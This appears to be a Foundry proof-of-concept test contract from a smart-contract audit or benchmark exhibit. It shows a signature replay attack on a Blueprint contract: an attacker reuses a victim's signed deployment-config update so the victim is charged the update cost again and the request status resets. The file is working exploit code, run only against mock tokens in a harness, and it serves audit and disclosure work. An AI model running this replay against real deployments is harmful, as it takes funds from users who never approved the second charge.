// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

interface IBlueprintStatus_112_L10_r1 {
    function requestDeploymentStatus(bytes32 requestID) external view returns (uint8, address);
}

contract Exploit_112_L10_r1 is ExhibitHarness {
    uint256 private constant COST = 100 ether;

    function exploit() internal override {
        uint256 pk = 0xA11CE;
        address alice = vm.addr(pk);
        address bob = vm.addr(0xB0B);

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _configurePayment();
        _fundAndApprove(alice);

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));

        bytes32 requestID = _createAgent(alice);
        _directUpdate(alice, requestID);

        bytes memory sig = _signUpdate(pk, "config2");
        _withSigUpdate(bob, requestID, "config2", sig);
        _submitProof(requestID, "proof1");

        uint256 balBefore = mockToken.balanceOf(alice);

        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, "config2", sig
        );

        assertEq(mockToken.balanceOf(alice), balBefore - COST, "replay did not charge victim");

        (uint8 status, ) = IBlueprintStatus_112_L10_r1(address(blueprint)).requestDeploymentStatus(requestID);
        assertEq(status, 2, "status not reset to Pickup");
    }

    function _configurePayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundAndApprove(address alice) private {
        mockToken.mint(alice, 1000 ether);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgent(address alice) private returns (bytes32 requestID) {
        vm.prank(alice);
        requestID = blueprint.createAgentWithToken(
            projectId, "proposal", workerAddress, "server", address(mockToken)
        );
    }

    function _directUpdate(address alice, bytes32 requestID) private {
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfig(
            address(mockToken), projectId, requestID, "config1"
        );
    }

    function _signUpdate(uint256 pk, string memory config) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(
            projectId, config, "app.crestal.network"
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function _withSigUpdate(
        address caller,
        bytes32 requestID,
        string memory config,
        bytes memory sig
    ) private {
        vm.prank(caller);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, config, sig
        );
    }

    function _submitProof(bytes32 requestID, string memory proof) private {
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projectId, requestID, proof);
    }
}
